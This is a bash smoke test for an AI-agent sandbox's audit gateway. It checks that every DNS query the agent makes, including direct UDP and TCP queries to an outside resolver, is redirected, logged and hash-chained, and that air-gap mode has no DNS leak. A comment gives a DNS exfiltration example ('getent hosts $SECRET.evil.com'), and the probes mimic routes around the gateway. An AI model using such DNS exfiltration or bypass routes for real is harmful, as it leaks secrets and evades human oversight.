#!/usr/bin/env bash
# pass/fail/skip always return 0, so `cond && pass … || fail …` is a safe
# if/else here; the backticks in the prompt are literal text for the agent.
# shellcheck disable=SC2015,SC2016
# Host smoke test for M7 --audit Batch 3 (DNS logging): every DNS query the
# agent makes, through Docker's embedded resolver or straight at an outside
# resolver, over UDP or TCP, goes through the gateway's DNS listener and is in
# the log by name; DNS and Claude Code still work; the chain still verifies.
# Plus the --air-gap check: does Docker's embedded resolver forward external
# names from an internal network (a DNS leak from --air-gap without --audit)?
# Needs Docker, so run it on the host, from anywhere:
#
#   tests/smoke/audit-batch3.sh
#
# Safe next to a running Trigon session: it starts one container named
# smoke-dns in its own trigon-smoke-dns-* compose project, one short-lived
# container on a network of its own for the --air-gap check, uses the smoke
# settings dir (~/.trigon-settings-smoke, same login as audit-batch1.sh), and
# works in /tmp/trigon-smoke3. It never stops or removes anything it didn't start.
#
# The probes run inside the agent container as the agent's uid: the agent is
# asked to run probe.py, which makes each kind of DNS query and writes
# probe.json. (The dev image has no dig, so the queries are plain Python
# sockets.) Every query name carries a fresh random tag, so a name found in
# the log can only have come from this run.
set -uo pipefail

REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
TRIGON="$REPO/trigon-up.sh"
VERIFY=(python3 "$REPO/lib/audit_summary.py" --verify)
WORK="${SMOKE_WORK:-/tmp/trigon-smoke3}"
PROJ="$WORK/dns"
SMOKE_SETTINGS="${SMOKE_SETTINGS:-$HOME/.trigon-settings-smoke}"
AUDIT_ROOT="${TRIGON_AUDIT_DIR:-${XDG_STATE_HOME:-$HOME/.local/state}/trigon/audit}"
GW_IMAGE="${TRIGON_AUDIT_IMAGE:-trigon-audit-gw:latest}"
TAG="t$(od -An -N4 -tx1 /dev/urandom | tr -d ' \n')"

PASSES=0; FAILS=0; SKIPS=0
if [[ -t 1 ]]; then B=$'\e[1m'; G=$'\e[32m'; R=$'\e[31m'; Y=$'\e[33m'; N=$'\e[0m'; else B=; G=; R=; Y=; N=; fi
step() { printf '\n%s━━ %s%s\n' "$B" "$1" "$N"; printf '   why: %s\n' "$2"; }
pass() { printf '   %sPASS%s %s\n' "$G" "$N" "$1"; PASSES=$((PASSES+1)); }
fail() { printf '   %sFAIL%s %s\n' "$R" "$N" "$1"; FAILS=$((FAILS+1)); }
skip() { printf '   %sSKIP%s %s\n' "$Y" "$N" "$1"; SKIPS=$((SKIPS+1)); }
note() { printf '        %s\n' "$1"; }

# ── 0. Preflight ──────────────────────────────────────────────────────────────
step "0. Preflight" "the session needs Docker, the gateway image and a logged-in agent."
[[ "$(id -u)" -ne 0 ]] || { fail "run this as your normal user, not root"; exit 1; }
command -v docker >/dev/null || { fail "docker not found — run this on the Docker host"; exit 1; }
note "docker $(docker version --format '{{.Server.Version}}' 2>/dev/null || echo '?')"
if ! docker image inspect "$GW_IMAGE" >/dev/null 2>&1; then
  note "gateway image missing — building it (./build.sh --audit-gateway)"
  "$REPO/build.sh" --audit-gateway || { fail "gateway image build failed"; exit 1; }
fi
# The DNS listener is part of mitmproxy itself and the healthcheck is a mounted
# script, so the Batch 2 image should do; check what they rely on.
if tools="$(docker run --rm --entrypoint sh "$GW_IMAGE" -c 'command -v iptables && command -v ip6tables && command -v python3 && mitmdump --version | head -1' 2>&1)"; then
  pass "$GW_IMAGE has iptables, ip6tables, python3 ($(tail -1 <<<"$tools"))"
else
  fail "$GW_IMAGE lacks a tool the gateway needs. Rebuild it:"
  note "  $REPO/build.sh --audit-gateway"; note "$tools"
  exit 1
fi

AUTH_ARGS=()
if [[ -n "${ANTHROPIC_API_KEY:-}" ]]; then
  AUTH_ARGS=(--api)
  pass "using ANTHROPIC_API_KEY for the smoke session"
elif [[ -f "$SMOKE_SETTINGS/.claude/.credentials.json" ]]; then
  pass "using the smoke login in $SMOKE_SETTINGS"
else
  fail "no login for the smoke session yet. Do this once, then re-run this script:"
  note "  CLAUDE_SETTINGS_DIR=$SMOKE_SETTINGS $TRIGON $PROJ --name smoke-login"
  note "  (inside: type /login, finish the browser login, then /exit)"
  mkdir -p "$PROJ"
  exit 1
fi

if ! rm -rf "$WORK" 2>/dev/null; then
  fail "$WORK holds files your user can't delete (left by an earlier sudo/root run)."
  note "Remove it, then re-run this script:  sudo rm -rf $WORK"
  exit 1
fi
mkdir -p "$PROJ"

# The probes. Each records ok (an answer came back), the DNS rcode or the
# error, and elapsed seconds. The query names are what step 3 looks for.
cat > "$PROJ/probe.py" <<'PY'
import json, os, socket, struct, sys, time

TAG = sys.argv[1]
results = {}

def probe(name, fn):
    t0 = time.monotonic()
    try:
        results[name] = {"ok": True, "detail": fn()}
    except socket.timeout:
        results[name] = {"ok": False, "error": "timeout"}
    except OSError as exc:
        results[name] = {"ok": False, "error": "%s (errno %s)" % (exc.strerror or exc, exc.errno)}
    results[name]["elapsed"] = round(time.monotonic() - t0, 3)

def query(qname, qtype):
    qid = int.from_bytes(os.urandom(2), "big")
    labels = b"".join(bytes([len(l)]) + l.encode() for l in qname.split("."))
    return qid, struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + labels + b"\0" + struct.pack("!HH", qtype, 1)

RCODES = {0: "NOERROR", 2: "SERVFAIL", 3: "NXDOMAIN", 5: "REFUSED"}

def describe(reply, qid):
    rid, flags, _qd, an = struct.unpack_from("!HHHH", reply)
    if rid != qid:
        raise OSError(0, "reply id mismatch")
    return "%s, %d answer(s)" % (RCODES.get(flags & 15, flags & 15), an)

def udp_dns(server, qname, qtype=1):
    def fn():
        qid, q = query(qname, qtype)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(5)
            s.connect((server, 53))
            s.send(q)
            return describe(s.recv(4096), qid)
    return fn

def tcp_dns(server, qname, qtype=1):
    def fn():
        qid, q = query(qname, qtype)
        with socket.create_connection((server, 53), timeout=5) as s:
            s.settimeout(5)
            s.sendall(struct.pack("!H", len(q)) + q)
            n = struct.unpack("!H", s.recv(2))[0]
            data = b""
            while len(data) < n:
                chunk = s.recv(n - len(data))
                if not chunk:
                    break
                data += chunk
            return describe(data, qid)
    return fn

def https_head(host):
    def fn():
        import ssl
        ctx = ssl.create_default_context()
        with socket.create_connection((host, 443), timeout=10) as raw:
            with ctx.wrap_socket(raw, server_hostname=host) as s:
                s.sendall(b"HEAD / HTTP/1.1\r\nHost: " + host.encode() + b"\r\nConnection: close\r\n\r\n")
                return s.recv(64).decode("ascii", "replace").splitlines()[0]
    return fn

# Normal resolution still works (libc → /etc/resolv.conf → 127.0.0.11).
probe("resolve_github", lambda: socket.gethostbyname("github.com"))
probe("tcp_443", https_head("example.com"))
# The exfil shape: a unique name through the embedded resolver, the way
# `getent hosts $SECRET.evil.com` would. NXDOMAIN is expected; the point is
# that the name is in the log.
probe("libc_unique", lambda: socket.gethostbyname("libc-%s.example.com" % TAG))
# Raw queries, each with its own name: at the embedded resolver and at an
# outside one, over UDP and TCP; and a TXT (forwarded, not answered by mitmproxy).
probe("udp_embedded", udp_dns("127.0.0.11", "udp-embedded-%s.example.com" % TAG))
probe("tcp_embedded", tcp_dns("127.0.0.11", "tcp-embedded-%s.example.com" % TAG))
probe("udp_outside", udp_dns("1.1.1.1", "udp-outside-%s.example.com" % TAG))
probe("tcp_outside", tcp_dns("1.1.1.1", "tcp-outside-%s.example.com" % TAG))
probe("txt_forwarded", udp_dns("127.0.0.11", "txt-%s.example.com" % TAG, 16))
probe("a_answered", udp_dns("1.1.1.1", "example.com"))
results["uid"] = os.getuid()

out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "probe.json")
with open(out, "w") as fh:
    json.dump(results, fh, indent=1)
print("PROBE DONE: %d probes, results in probe.json" % (len(results) - 1))
PY
printf 'Run `python3 probe.py %s` in the current directory exactly once, then reply with the last line it printed. Do not edit or create any files yourself.\n' "$TAG" > "$WORK/prompt.md"
NAMES=(libc udp-embedded tcp-embedded udp-outside tcp-outside txt)

# ── 1. Session with the probes ────────────────────────────────────────────────
step "1. One --audit session runs the DNS probes" \
     "the probes must run as the agent's uid inside the agent container, behind the gateway."
note "query tag: $TAG; starting smoke-dns (output: $WORK/dns.out)…"
CLAUDE_SETTINGS_DIR="$SMOKE_SETTINGS" "$TRIGON" "$PROJ" --name smoke-dns --audit --yolo \
  --prompt-file "$WORK/prompt.md" ${AUTH_ARGS[@]+"${AUTH_ARGS[@]}"} </dev/null >"$WORK/dns.out" 2>&1 &
PID=$!

# While it runs, read the gateway's rules, listeners and health from outside.
gw=""
for _ in $(seq 1 60); do
  gw="$(docker ps --format '{{.Names}}' 2>/dev/null | grep -m1 '^trigon-smoke-dns-.*audit-gw' || true)"
  [[ -n "$gw" ]] && break
  kill -0 "$PID" 2>/dev/null || break
  sleep 1
done
health=""
if [[ -n "$gw" ]]; then
  for _ in $(seq 1 30); do
    health="$(docker inspect --format '{{.State.Health.Status}}' "$gw" 2>/dev/null || true)"
    [[ "$health" == healthy ]] && break
    kill -0 "$PID" 2>/dev/null || break
    sleep 1
  done
  docker exec "$gw" sh -c 'echo "## iptables -S"; iptables -S; echo "## iptables -t nat -S"; iptables -t nat -S;
    echo "## mitmdump"; tr "\0" " " </proc/1/cmdline; echo' >"$WORK/gw-rules.txt" 2>&1
  docker inspect --format '{{json .State.Health}}' "$gw" >"$WORK/gw-health.json" 2>&1
fi

wait "$PID"; rc=$?
[[ $rc -eq 0 ]] && pass "session exited 0" || fail "session exited $rc — see $WORK/dns.out"

step "1b. DNS rules, listener and healthcheck are in place" \
     ":53 caught ahead of Docker's resolver DNAT, no udp/53 ACCEPT, healthy only with DNS logged."
[[ "$health" == healthy ]] && pass "gateway healthcheck: healthy (TCP listener + DNS answered by the addon)" \
  || fail "gateway health: '${health:-not seen}' (see $WORK/gw-health.json)"
if [[ -s "$WORK/gw-rules.txt" ]]; then
  rules="$(cat "$WORK/gw-rules.txt")"
  nat_out="$(sed -n '/^## iptables -t nat -S/,/^## mitmdump/p' <<<"$rules" | grep -- '^-A OUTPUT ')"
  first2="$(head -2 <<<"$nat_out")"
  grep -q -- '-p udp .*--dport 53 -j TRIGON_DNS' <<<"$first2" && grep -q -- '-p tcp .*--dport 53 -j TRIGON_DNS' <<<"$first2" \
    && pass "nat OUTPUT starts with the udp+tcp :53 jumps" || { fail "the :53 jumps are not first in nat OUTPUT:"; note "$nat_out"; }
  dns_line="$(grep -n -- 'TRIGON_DNS' <<<"$nat_out" | tail -1 | cut -d: -f1)"
  docker_line="$(grep -n -- 'DOCKER_OUTPUT' <<<"$nat_out" | head -1 | cut -d: -f1)"
  if [[ -z "$docker_line" ]]; then
    fail "no DOCKER_OUTPUT jump in nat OUTPUT — not on a network with Docker's embedded resolver?"
  elif [[ -n "$dns_line" && "$dns_line" -lt "$docker_line" ]]; then
    pass "they come before Docker's -d 127.0.0.11 -j DOCKER_OUTPUT"
  else
    fail "Docker's DNAT runs before the :53 jumps"
  fi
  grep -q -- '-A TRIGON_DNS -p udp -j REDIRECT --to-ports 5353' <<<"$rules" && grep -q -- '-A TRIGON_DNS -p tcp -j REDIRECT --to-ports 5353' <<<"$rules" \
    && pass "TRIGON_DNS redirects udp and tcp to :5353" || fail "TRIGON_DNS REDIRECT rules missing (see $WORK/gw-rules.txt)"
  grep -q -- '--dport 53 -j ACCEPT' <<<"$rules" && fail "a :53 ACCEPT is still in the filter" || pass "no :53 ACCEPT in the filter"
  grep -q -- '-A TRIGON_EGRESS -d 127.0.0.1/32 -p udp .*--dport 5353 -j ACCEPT' <<<"$rules" \
    && pass "UDP redirected to the listener is accepted (needed for queries to outside resolvers)" \
    || fail "no ACCEPT for udp to 127.0.0.1:5353 — queries to 1.1.1.1:53 would be refused"
  grep -q -- '-A TRIGON_EGRESS -d 127.0.0.11/32 .*trigon-blocked:dns.* -j REJECT' <<<"$rules" \
    && pass "agent packets to 127.0.0.11 are rejected (bypass backstop)" || fail "no trigon-blocked:dns REJECT"
  n="$(grep -c -- 'trigon-blocked:.*-j REJECT' <<<"$rules")"
  [[ "$n" -eq 4 ]] && pass "4 IPv4 REJECT rules (dns, udp, icmp, other)" || fail "expected 4 tagged IPv4 REJECT rules, found $n"
  grep -q -- '--mode dns@127.0.0.1:5353' <<<"$rules" && pass "mitmdump runs a dns listener on 127.0.0.1:5353" \
    || fail "mitmdump has no dns@127.0.0.1:5353 mode: $(sed -n '/## mitmdump/{n;p;}' "$WORK/gw-rules.txt")"
else
  fail "could not read the gateway's rules (gateway container: '${gw:-not seen}')"
fi

# ── 2. Probe results ──────────────────────────────────────────────────────────
PJ="$PROJ/probe.json"
# probe NAME FIELD → the field of one probe result, empty if absent.
probe() { python3 -c 'import json,sys; r=json.load(open(sys.argv[1])).get(sys.argv[2],{}); v=r.get(sys.argv[3],""); print(v if not isinstance(v,bool) else str(v).lower())' "$PJ" "$1" "$2" 2>/dev/null; }
# answered NAME LABEL → pass if the query got a DNS reply (any rcode).
answered() {
  if [[ "$(probe "$1" ok)" == "true" ]]; then
    pass "$2 answered in $(probe "$1" elapsed)s: $(probe "$1" detail)"
  else
    fail "$2 got no answer: $(probe "$1" error) after $(probe "$1" elapsed)s"
  fi
}

step "2. Claude Code and DNS still work through the gateway" \
     "the agent had to reach its provider to run the probe at all; names must still resolve."
if [[ -f "$PJ" ]]; then
  pass "the agent ran probe.py (uid $(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["uid"])' "$PJ"))"
  [[ "$(probe resolve_github ok)" == "true" ]] && pass "github.com resolves: $(probe resolve_github detail)" || fail "github.com does not resolve: $(probe resolve_github error)"
  [[ "$(probe tcp_443 ok)" == "true" ]] && pass "https://example.com: $(probe tcp_443 detail)" || fail "tcp/443 failed: $(probe tcp_443 error)"
  [[ "$(probe a_answered detail)" == NOERROR* ]] && pass "A example.com via 1.1.1.1 (redirected): $(probe a_answered detail)" \
    || fail "A example.com via 1.1.1.1: $(probe a_answered error)$(probe a_answered detail)"

  step "2b. Every kind of DNS query is answered by the gateway" \
       "UDP and TCP, at the embedded resolver and at 1.1.1.1; any rcode will do (the unique names usually get NXDOMAIN)."
  note "libc lookup of the unique name: $(probe libc_unique error)$(probe libc_unique detail) (an error is expected)"
  answered udp_embedded  "UDP to 127.0.0.11"
  answered tcp_embedded  "TCP to 127.0.0.11"
  answered udp_outside   "UDP to 1.1.1.1"
  answered tcp_outside   "TCP to 1.1.1.1"
  answered txt_forwarded "TXT (forwarded upstream)"
else
  fail "no $PJ — the agent didn't run the probe; see $WORK/dns.out"
fi

# ── 3. The log ────────────────────────────────────────────────────────────────
step "3. Every probe's query name is in the log" \
     "a name that resolved without a dns record would be an unlogged channel."
# shellcheck disable=SC2012  # our own paths; newest first is the point
log="$(ls -t "$AUDIT_ROOT"/dns-*/session-trigon-smoke-dns-*.jsonl 2>/dev/null | head -1)"
if [[ -n "$log" ]]; then
  pass "log: $log"
  facts="$(python3 - "$log" "$TAG" "${NAMES[@]}" <<'PY'
import json, sys
recs = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
tag, names = sys.argv[2], sys.argv[3:]
dns = [r for r in recs if r.get("type") == "dns"]
qnames = [q.get("qname", "") for r in dns for q in (r.get("questions") or [r])]
for n in names:
    hits = [r for r in dns if r.get("qname", "").startswith("%s-%s." % (n, tag))]
    print("%s=%d|%s" % (n, len(hits), ";".join(sorted({"%s %s %s" % (r.get("transport"), r.get("qtype"),
          r.get("rcode") or ("upstream " + r["upstream"] if r.get("upstream") else r.get("error", "?"))) for r in hits}))))
print("dns_total=%d" % len(dns))
print("tagged=%d" % sum(1 for q in qnames if tag in q))
print("anthropic=%d" % sum(1 for q in qnames if "anthropic.com" in q))
print("healthcheck=%d" % sum(1 for q in qnames if "trigon-healthcheck" in q))
print("answers_ok=%d" % sum(1 for r in dns if r.get("qname") == "example.com" and r.get("qtype") == "A" and r.get("answers")))
print("blocked_last=%d" % (1 if recs and recs[-1].get("type") == "blocked" else 0))
b = [r for r in recs if r.get("type") == "blocked"]
b = b[-1] if b else {}
print("bdns=%d" % b.get("blocked", {}).get("dns", {}).get("packets", -1))
print("berror=%s" % b.get("error", ""))
PY
)"
  fact() { grep "^$1=" <<<"$facts" | cut -d= -f2-; }
  for n in "${NAMES[@]}"; do
    f="$(fact "$n")"
    [[ "${f%%|*}" -ge 1 ]] && pass "$n-$TAG.example.com logged (${f#*|})" || fail "no dns record for $n-$TAG.example.com"
  done
  [[ "$(fact answers_ok)" -ge 1 ]] && pass "A example.com logged with its answer IPs" || fail "no A example.com record with answers"
  [[ "$(fact anthropic)" -ge 1 ]] && pass "the agent's own provider lookups logged (*.anthropic.com)" || note "no *.anthropic.com query logged (fine with a non-Anthropic provider)"
  [[ "$(fact healthcheck)" -eq 0 ]] && pass "no healthcheck queries in the log" || fail "$(fact healthcheck) healthcheck queries were logged"
  note "dns records: $(fact dns_total)"
  [[ "$(fact blocked_last)" -eq 1 ]] && pass "last record is the blocked record" || fail "no blocked record at the end of the log"
  [[ -z "$(fact berror)" ]] && pass "all counters read" || fail "counter error: $(fact berror)"
  [[ "$(fact bdns)" -eq 0 ]] && pass "blocked dns=0: no query bypassed the listener" || fail "blocked dns=$(fact bdns) (expected 0; -1 = counter missing)"
  base="$(basename "$log" .jsonl)"; sum="$(dirname "$log")/summary-${base#session-}.txt"
  if grep -q '^DNS queries:' "$sum" 2>/dev/null; then
    pass "summary: $(grep '^DNS queries:' "$sum")"
    grep -q "udp-outside-$TAG" "$sum" && pass "summary lists the query names" || fail "summary does not list udp-outside-$TAG"
  else
    fail "summary has no DNS queries line ($sum)"
  fi
else
  fail "no log under $AUDIT_ROOT/dns-*/ — see $WORK/dns.out"
fi

step "3b. The chain verifies against the head printed at session end" \
     "dns records are chained like any other line."
head_hash="$(grep -o 'head sha256:[0-9a-f]\{64\}' "$WORK/dns.out" | tail -1 | cut -d: -f2)"
if [[ -n "$log" && -n "$head_hash" ]]; then
  out="$("${VERIFY[@]}" "$log" "$head_hash")" && pass "verify: $out" || fail "verify: $out"
else
  fail "no head hash in $WORK/dns.out — finalize didn't print one"
fi

# ── 4. --air-gap: does the embedded resolver forward from an internal network? ─
# --air-gap (without --audit) puts the agent on a compose network with
# `internal: true`, i.e. `docker network create --internal`. Docker's embedded
# resolver answers on every user-defined network; if it still forwards external
# names there, DNS is a way out of --air-gap (CVE-2024-29018 class; Moby
# 26.0.0 / 25.0.5 / 23.0.11 stopped forwarding on internal networks). Checked
# directly with a throwaway container — the same Docker mechanism, without
# needing a local LLM provider. This only reports; it changes nothing.
step "4. --air-gap: no DNS forwarding from an internal network" \
     "an external name resolving on an internal network would be a DNS leak around --air-gap."
lookup='import socket, sys
out = []
for n in sys.argv[1:]:
    try:
        out.append("%s=%s" % (n, socket.gethostbyname(n)))
    except OSError as e:
        out.append("%s=FAIL(%s)" % (n, e))
print(" ".join(out))'
NET_INT="trigon-smoke-airgap-${TAG}"
NET_EXT="trigon-smoke-ext-${TAG}"
if docker network create --internal "$NET_INT" >/dev/null && docker network create "$NET_EXT" >/dev/null; then
  ctl="$(docker run --rm --network "$NET_EXT" --user 1000:1000 --cap-drop ALL --entrypoint python3 "$GW_IMAGE" -c "$lookup" example.com github.com 2>&1)"
  int="$(docker run --rm --network "$NET_INT" --user 1000:1000 --cap-drop ALL --entrypoint python3 "$GW_IMAGE" -c "$lookup" example.com github.com 2>&1)"
  docker network rm "$NET_INT" "$NET_EXT" >/dev/null 2>&1
  note "normal network:   $ctl"
  note "internal network: $int"
  if [[ "$ctl" == *FAIL* || "$ctl" != *example.com=* ]]; then
    skip "the control lookup on a normal network failed, so the internal result means nothing"
  elif ! grep -qE '=[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' <<<"$int"; then
    pass "external names do not resolve on an internal network: --air-gap has no DNS leak on this Docker"
  else
    fail "DNS LEAK: external names resolve on an internal network, so --air-gap (without --audit) lets DNS out"
    note "Not fixed here: changing plain --air-gap needs a decision first. Report this result."
  fi
else
  docker network rm "$NET_INT" "$NET_EXT" >/dev/null 2>&1
  fail "could not create the test networks"
fi

step "5. Nothing left behind" "compose down at exit removes the session's containers and networks."
left_c="$(docker ps -a --format '{{.Names}}' | grep -E '^(smoke-dns|trigon-smoke-dns-)' || true)"
left_n="$(docker network ls --format '{{.Name}}' | grep -E '^trigon-smoke-(dns-|airgap-|ext-)' || true)"
[[ -z "$left_c" ]] && pass "no smoke containers left" || { fail "leftover containers:"; note "$left_c"; }
[[ -z "$left_n" ]] && pass "no smoke networks left"   || { fail "leftover networks:";   note "$left_n"; }

# ── Result ────────────────────────────────────────────────────────────────────
printf '\n%s━━ Result: %d passed, %d failed, %d skipped%s\n' "$B" "$PASSES" "$FAILS" "$SKIPS" "$N"
printf '   session output: %s/dns.out   gateway rules: %s/gw-rules.txt   probes: %s\n' "$WORK" "$WORK" "$PJ"
[[ $FAILS -eq 0 ]]
